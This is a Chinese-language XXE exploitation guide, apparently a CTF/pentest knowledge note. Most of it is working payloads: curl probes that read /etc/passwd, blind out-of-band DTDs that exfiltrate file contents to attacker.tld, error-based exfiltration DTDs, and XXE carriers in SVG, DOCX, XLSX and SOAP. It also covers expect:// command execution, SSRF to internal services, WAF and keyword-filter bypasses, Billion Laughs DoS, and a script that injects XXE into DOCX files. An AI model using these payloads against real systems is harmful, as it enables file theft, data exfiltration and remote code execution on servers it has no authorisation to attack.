---
title: XXE 深挖：盲注外带、DTD 嵌套与多载体注入
categories: ["web"]
topics: ["XXE", "盲 XXE", "OOB 外带", "DTD 嵌套", "XML 载体"]
signals: ["DOCTYPE", "SYSTEM", "ENTITY", "svg", "docx", "SOAP"]
load_when: 目标解析 XML（上传/接口/SOAP/Office 文件/SVG 头像），但没有任何回显，或实体被部分过滤、需要换载体和协议扩展时
---

# XXE 深挖：盲注外带、DTD 嵌套与多载体注入

> **适用版本**：libxml2 与 PHP 8.x、Java Xerces/JAXP、.NET XmlReader 的默认行为差异极大；`expect://` 需 PECL expect 扩展，`netdoc://`/`jar:` 在部分 JDK 版本被移除或限制，所有涉及版本/扩展处标「需实测」
> **最后更新**：2026-12-05
> **覆盖**：四种回显形态、盲 XXE 外部 DTD 与参数实体外带、DTD 嵌套与报错回显、SVG/DOCX/XLSX/SOAP 载体、PHP 与 Java 的协议扩展、解析器配置差异
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：请求体是 XML，或上传接口接受 `image/svg+xml`、`.docx`、`.xlsx`、`.soap`、`.rss`；把 `Content-Type` 从 `application/json` 改成 `application/xml` 后服务端不报 415 而是正常处理；或者用 `<!DOCTYPE x [<!ENTITY y "z">]><x>&y;</x>` 能读出 `z` —— 说明实体被展开，只剩"能不能读外部资源"和"读出来往哪送"两个问题。

**5 分钟命令清单**

```bash
# 1. 最轻量的实体展开探测：能回显 z 就说明内部实体可用
curl -s -X POST "$T/api" -H 'Content-Type: application/xml' \
  -d '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY y "z">]><x>&y;</x>'

# 2. 外部实体 + 本地文件（有回显时一步到位）
curl -s -X POST "$T/api" -H 'Content-Type: application/xml' \
  -d '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>'

# 3. 盲测外带：先只看 DNS 回连，确认能出网
curl -s -X POST "$T/api" -H 'Content-Type: application/xml' \
  -d '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY % d SYSTEM "http://xxxx.oast.fun/e.dtd"> %d;]><x>1</x>'

# 4. 报错回显探测：不存在的文件会带出 DTD 解析错误
curl -s -X POST "$T/api" -H 'Content-Type: application/xml' \
  -d '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY f SYSTEM "file:///nonexistent">]><x>&f;</x>'

# 5. 换载体：SVG 头像接口往往直接透传给解析器
curl -s -X POST "$T/avatar" -H 'Content-Type: image/svg+xml' --data-binary @xxe.svg

# 6. 协议扩展可用性（PHP 目标优先试 expect）
php -r 'var_dump(get_loaded_extensions());' | grep -i expect
```

| 现象 | 推断 |
| --- | --- |
| 返回 `z` | 实体展开可用，有回显时基本等于可直接读文件 |
| 返回 500 + `failed to load external entity` | 外部实体在加载，只是路径错或没权限，改路径/换协议即可 |
| 返回 500 + `DOCTYPE is disallowed` | 解析器开了 `disallow-doctype-decl`，需要换一个解析入口或载体 |
| 无报错、无内容，但 collaborator 收到 DNS | 盲 XXE 成立，走外部 DTD 外带 |
| 无报错、无回连 | 要么不解析 XML，要么禁网+禁外部实体，转 Office/SOAP 其他入口 |
| 上传 .docx 后 500 但 .xml 正常 | 服务端对 Office 文件用了不同解析器，值得单独测 |

## 核心知识点

### 四种回显形态

XXE 的"回显"不止一种，先分类再决定 payload：

1. **直接回显**：`<x>&f;</x>` 的内容被原样写回响应。
2. **报错回显**：非法实体让解析器抛异常，异常消息里带着已解析内容（Java 最常见）。
3. **OOB 外带**：内容拼进 URL 打回攻击者（DNS/HTTP/FTP）。
4. **侧信道**：文件存在与否影响响应长度/耗时/状态码，用于逐字节猜。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```

读 PHP 源码时用过滤器包装，避免 `<?php` 被当成标签解析破坏输出：

```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php"> ]>
<r>&xxe;</r>
```

### 盲 XXE：外部 DTD 与参数实体外带

无回显时，核心是"把读到的内容变成一次出网请求"。最小结构：

**主文档**

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % remote SYSTEM "http://attacker.tld/e.dtd">
  %remote;
]>
<r>1</r>
```

**e.dtd（放在攻击者 HTTP 服务上）**

```dtd
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % all  "<!ENTITY &#37; send SYSTEM 'http://attacker.tld/?d=%file;'>">
%all;
%send;
```

关键机制：`&#37;` 就是 `%`，用来在实体值里"再定义"一个参数实体 `send`；`%all;` 展开后，`%file;` 才被当作参数实体引用去解析，从而把文件内容拼进 URL。**这个技巧必须写在外部 DTD 里**，写进内部子集会被 XML 规范禁止（见易错点）。

限制与对策：

- 文件内容含换行/空格/特殊字符时，URL 拼接会截断 → 用 `convert.base64-encode`（PHP）或改用 FTP 外带（内容变 hostname 的一部分，服务端 FTP 库通常只取单行）。
- 目标只允许 DNS 出网时，把内容编码进子域名：`<内容>.attacker.tld`，需要多级域名与可观测的权威 DNS。
- 若外带失败，退回报错回显：把内容塞进一个必然失败的 SYSTEM 路径。

### DTD 嵌套与报错回显

Java 系解析器会把"加载失败"的完整路径打进异常，于是可以构造"错误消息即输出通道"：

**主文档**

```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % remote SYSTEM "http://attacker.tld/err.dtd"> %remote; ]>
<r>1</r>
```

**err.dtd**

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

解析器尝试加载 `file:///nonexistent/<文件内容>`，失败后把整条路径写进异常，响应里就能看到 `/etc/passwd`。多级嵌套还可以把层数拉深（`eval2 → eval1 → error`），用于绕过对单层 `%eval` 关键字的关键词过滤。

**无出网时的本地 DTD 复用**：找机器上已存在的合法 DTD（发行版自带的各类 `.dtd`，常见位于 `/usr/share/xml/`、`/usr/share/sgml/` 下），用 `SYSTEM "file:///usr/share/.../xxx.dtd"` 载入它，再覆盖其中的某个实体声明，把报错通道接上。具体可用文件随发行版变化，**必须实测枚举**。

### 载体：SVG / DOCX / XLSX / SOAP

同一套 payload，换壳就能过 WAF 和 MIME 校验：

**SVG（头像、图标、图表导入）**

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

**DOCX**：本质是 zip，注入点 `word/document.xml`。DOCTYPE 必须放在 XML 声明之后、根元素之前，且 DOCTYPE 名要与根元素名一致：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE w:document [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<w:document xmlns:w="..."><w:body>&xxe;</w:body></w:document>
```

**XLSX**：注入 `xl/sharedStrings.xml`（字符串表，最容易触发解析）或 `xl/workbook.xml`；`[Content_Types].xml` 不要动，改写后保持 zip 结构完整即可。

**SOAP**：中间件往往只校验 `SOAPAction` 而不校验 body 结构，DOCTYPE 放在 `soap:Envelope` 之前：

```http
POST /ws/UserService HTTP/1.1
Content-Type: text/xml; charset=utf-8
SOAPAction: "getUser"

<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><getUser><name>&xxe;</name></getUser></soap:Body>
</soap:Envelope>
```

其他常见载体：RSS/Atom 订阅导入、PDF 生成器读取的 XMP 元数据、`.xlsx`/`.pptx` 的 `docProps`、以及"上传 XML 配置文件"类功能。

### 协议扩展：PHP expect 与 Java 协议 handler

XXE 的可利用面取决于底层协议 handler，而不只是 `file://`：

| 语言/运行时 | 协议 | 用途 | 前提 |
| --- | --- | --- | --- |
| PHP | `php://filter/...` | 读源码并 base64 输出，避免标签被吞 | 默认可用 |
| PHP | `expect://id` | 直接命令执行 | 需 PECL expect 扩展，默认几乎不存在「需实测」 |
| PHP | `phar://` | 触发反序列化 | 需能上传 phar 且后续有文件操作 |
| Java | `jar:file:///path/app.jar!/` | 读 jar 内条目、探测文件存在 | JDK 内置 handler |
| Java | `netdoc:///etc/passwd` | 旧 JDK 的文本读取 handler | 新版本可能已移除「需实测」 |
| Java | `gopher://` / `ftp://` | 把 XXE 升级成 SSRF 打内网 | 需目标可出网到内网端口 |
| 通用 | `http(s)://` | OOB 外带、加载远程 DTD | 需出网 |

Java 侧的一个实用技巧：用 `jar:` 指向一个非 jar 文件，解析器会抛出"zip END header not found"之类的错误，错误里带有部分内容，可作为报错回显的替代通道「需实测」。

### 解析器与配置差异

- **libxml2 / PHP**：`libxml_disable_entity_loader()` 在 PHP 8.0 被废弃；libxml ≥ 2.9.0 默认**不加载外部实体**，因此"老靶机可打、新环境打不动"很常见。判断方法：`php -r 'echo LIBXML_DOTTED_VERSION;'`。
- **Java JAXP**：默认允许 DOCTYPE 与外部实体，防护要显式设 `disallow-doctype-decl`、`external-general-entities=false`、`ACCESS_EXTERNAL_DTD=""` 等一串 feature，漏一个就还能打。
- **.NET**：`XmlReaderSettings.DtdProcessing` 决定是否解析 DTD，`XmlResolver` 决定能否取外部资源。
- **Python lxml**：`XMLParser(resolve_entities=True)` 是默认值，但 `no_network=True` 也默认开启 —— 本地文件能读、远程 DTD 加载不了，这解释了"本地读成功但 OOB 不回连"的现象。
- **浏览器/前端解析**：`DOMParser` 不加载外部实体，所以前端解析不算数，必须找到服务端解析点。

## 攻击链与解题流程

### Step 1 定位 XML 解析点

**目的**：确认哪个入口真的把请求体/文件交给 XML 解析器。
**命令**：对候选接口逐个发「内部实体」探针 `<!DOCTYPE x [<!ENTITY y "z">]><x>&y;</x>`，看回显或状态码差异；同时改 `Content-Type` 试 `application/xml`、`text/xml`、`application/soap+xml`。
**前提**：有可回显或至少可区分错误的响应。
**失败分支**：全部返回 400 `malformed` 说明解析了但实体没展开 → 试 `SYSTEM` 外部实体；返回 415 → 换 `Content-Type` 或换上传型入口；无任何差异 → 用 `XInclude` 探针试探是否只是不支持 DOCTYPE。

### Step 2 建立回显通道

**目的**：在有回显时直接读文件，无回显时搭好 OOB 基础设施。
**命令**：本地起 DTD 托管 `python3 -m http.server 80`（目录里放 `e.dtd`），或起 interactsh；主文档指向 `http://<你的域名>/e.dtd`。
**前提**：目标能出网，且 DTD 可被 HTTP 取到。
**失败分支**：DNS 有记录但 HTTP 无请求 → 说明解析器只解析域名不取内容（或被出网策略拦），改用 DNS 外带；完全不回连 → 试 `file://` 本地读 + 报错回显。

### Step 3 读取目标内容

**目的**：拿到 flag 文件、源码、配置或凭证。
**命令**：`<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag">`（PHP）或 `file:///flag`（其他）；读不到就列目录：PHP 用 `glob://`，Java 直接试 `file:///`。
**前提**：进程有读权限。
**失败分支**：`Permission denied` → 换 `/proc/self/environ`、`/proc/self/cmdline` 找路径线索；`No such file` → 用报错回显逐个试 `/flag`、`/flag.txt`、`/app/flag`、`/var/www/html/flag.php`。

### Step 4 从读文件升级到执行或横向

**目的**：把文件读升级成 RCE 或内网访问。
**命令**：PHP 目标试 `expect://id`；Java 目标试 `jar:` 读依赖版本，再按组件找已知 gadget；需要打内网时把 XXE 当 SSRF 用（`SYSTEM "http://127.0.0.1:6379/"`），配合协议走私篇的 gopher 能力。
**前提**：存在对应扩展/依赖/内网服务。
**失败分支**：`expect://` 报 `Unable to find wrapper` → 扩展未装，转 `phar://` 反序列化或 `php://filter` 读源码找其他洞；Java 无 gadget → 只做信息泄露交付。

### Step 5 载体迁移与验证

**目的**：入口 A 被封时换载体 B，并确认"不是误报"。
**命令**：把同一 payload 塞进 SVG（`Content-Type: image/svg+xml`）、DOCX（改 `word/document.xml` 后重打包）、XLSX（`xl/sharedStrings.xml`）、SOAP（保留 `SOAPAction`）。
**前提**：存在对应上传/导入功能。
**失败分支**：上传后只存不解析 → 找"预览/缩略图/格式转换"触发点；Office 文件被拒绝 → 检查 zip 是否损坏（`unzip -t`），以及 DOCTYPE 是否放在了根元素之前。

## 常见变体与绕过

- **内部子集限制**：`%` 参数实体引用不能出现在内部子集的标记声明内部，所以 `%all;` 嵌套必须放外部 DTD；把 payload 拆成两段（主文档只引 `%remote;`）是绕过该限制的唯一正路。
- **关键词过滤**：`SYSTEM`/`ENTITY`/`DOCTYPE` 进黑名单时，用大小写、属性顺序、`PUBLIC` 代替 `SYSTEM`，或用 UTF-16/UTF-7 编码整个 XML（部分解析器按 BOM 识别编码）。
- **`file://` 被禁**：试 `php://filter`（PHP）、`jar:`/`netdoc:`（Java）、`phar://`；也可用 `http://` 把本地文件通过内网反代读回。
- **出网被禁**：纯本地利用 —— 报错回显、本地 DTD 复用、侧信道逐字节判断，不依赖任何出网。
- **WAF 只看 body 开头**：把 DOCTYPE 放到 XML 声明之后但用注释/空白填充前缀，或在 SOAP 的 `soap:Header` 里塞无关元素让签名校验先过。
- **实体名混淆**：`<!ENTITY % a "...">` 与 `%a;` 之间插注释 `%a<!--x-->;`，可绕过简单正则。
- **递归实体（Billion Laughs）**：`<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;...">` 指数展开，用于 DoS 而非读文件，CTF 里一般只在"拒绝服务"题型出现。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/说明 |
| --- | --- | --- |
| python3 + zipfile | 注入 DOCX/XLSX 并重打包 | 标准库即可 |
| python3 -m http.server | 托管 `e.dtd` | 需公网可达或内网可回连 |
| interactsh-client | 观测 DNS/HTTP/FTP 回连 | 需出网 |
| lxml | 本地复现解析行为，验证 payload 是否合法 | `resolve_entities=True` 为其默认 |
| xmllint | 语法校验，排查"解析器没吃到 payload" | libxml2-utils |
| unzip / zip | 拆解 Office 载体并检查完整性 | `unzip -t` 验证 |

### 脚本：给 DOCX 注入 XXE 并回读校验

```python
#!/usr/bin/env python3
# 用法: python3 docx_xxe.py in.docx out.docx 'file:///etc/passwd'
import sys, zipfile

src, dst, uri = sys.argv[1], sys.argv[2], sys.argv[3]
doctype = '<!DOCTYPE w:document [<!ENTITY xxe SYSTEM "%s">]>' % uri

with zipfile.ZipFile(src) as zin, zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zout:
    for info in zin.infolist():
        data = zin.read(info.filename)
        if info.filename == "word/document.xml":
            txt = data.decode("utf-8")
            idx = txt.find("?>") + 2              # 插在 XML 声明之后
            txt = txt[:idx] + "\n" + doctype + "\n" + txt[idx:]
            txt = txt.replace("<w:body>", "<w:body>&xxe;", 1)
            data = txt.encode("utf-8")
        zout.writestr(info, data)
print("written", dst)
```

自检：`unzip -p out.docx word/document.xml | head -c 300` 确认 DOCTYPE 与 `&xxe;` 都在；`unzip -t out.docx` 确认结构完整。

### 命令：盲 XXE 的 DTD 托管与观测

```bash
mkdir -p dtd && cd dtd
cat > e.dtd <<'EOF'
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all  "<!ENTITY &#37; send SYSTEM 'http://ATTACKER/?d=%file;'>">
%all;
%send;
EOF
python3 -m http.server 80          # 等待目标来取 e.dtd，并在访问日志里看到 ?d=...
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `%all;` 嵌套写进内部子集 | 报 `PEReferences forbidden in internal subset` 或实体未定义 | 把嵌套声明整体搬到外部 DTD，主文档只留 `%remote;` |
| 外带内容含换行 | 收不到请求，或只收到前半行 | 换 `convert.base64-encode`，或改用 FTP 外带 |
| 用 lxml 复现却 OOB 失败 | 本地读成功、远程 DTD 不加载 | lxml `no_network=True` 是默认，改 `XMLParser(no_network=False)` 再测 |
| DOCX 改了但服务端不报错 | 上传成功、无外带 | `unzip -p x.docx word/document.xml` 确认改动在；DOCTYPE 必须在根元素前 |
| DOCTYPE 名与根元素不一致 | 解析器报 `DOCTYPE not allowed` 或直接忽略 | DOCX 用 `w:document`，SVG 用 `svg`，SOAP 用 `soap:Envelope` |
| 以为 PHP 8 还能打外部实体 | 一切 payload 返回原样 | `php -r 'echo LIBXML_DOTTED_VERSION;'`，2.9.0+ 默认不加载外部实体 |
| `expect://` 写了没反应 | `Unable to find wrapper "expect"` | `php -m \| grep expect` 确认扩展 |
| 报错被框架吞掉 | 500 但无 XML 错误详情 | 抓响应全文/看 `X-Debug` 头，或改用 OOB 通道 |

## 进阶方向

- **本地 DTD 复用自动化**：对目标发行版枚举自带 DTD，自动组合出报错回显通道，完全不依赖出网。
- **XXE → 反序列化**：Java 的 `jar:` + 组件 gadget、PHP 的 `phar://`，把文件读升级为 RCE。
- **协议走私联动**：XXE 作为 SSRF 原语，配合 gopher 打内网 Redis/FastCGI（见同目录 `web-ssrf-protocol-smuggling.md`）。
- **编码绕过研究**：UTF-16/UTF-7/BOM 组合下不同解析器的识别差异，是绕过"只扫描 UTF-8 明文 DOCTYPE"类 WAF 的常见突破口。
- **Office 文档链路**：`docProps/core.xml`、XMP 元数据、缩略图生成服务，往往比 `document.xml` 更少被过滤。

## 参考来源

1. OWASP XML External Entity Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html（访问于 2026-12-05）
2. OWASP：XML External Entity (XXE) Processing — https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing（访问于 2026-12-05）
3. W3C XML 1.0 规范（实体声明与内部子集约束）— https://www.w3.org/TR/xml/#sec-entity-decl（访问于 2026-12-05）
4. libxml2 项目文档与安全说明 — https://gitlab.gnome.org/GNOME/libxml2/-/wikis/home（访问于 2026-12-05）
5. PHP 手册：php:// 流包装器 — https://www.php.net/manual/en/wrappers.php.php（访问于 2026-12-05）
6. PHP 手册：expect:// 流包装器 — https://www.php.net/manual/en/wrappers.expect.php（访问于 2026-12-05）
7. Java SE 8：java.net.URL 协议处理器 — https://docs.oracle.com/javase/8/docs/api/java/net/URL.html（访问于 2026-12-05）
8. SVG 2 规范 — https://www.w3.org/TR/SVG2/（访问于 2026-12-05）
9. ECMA-376（Office Open XML 文件格式）— https://ecma-international.org/publications-and-standards/standards/ecma-376/（访问于 2026-12-05）
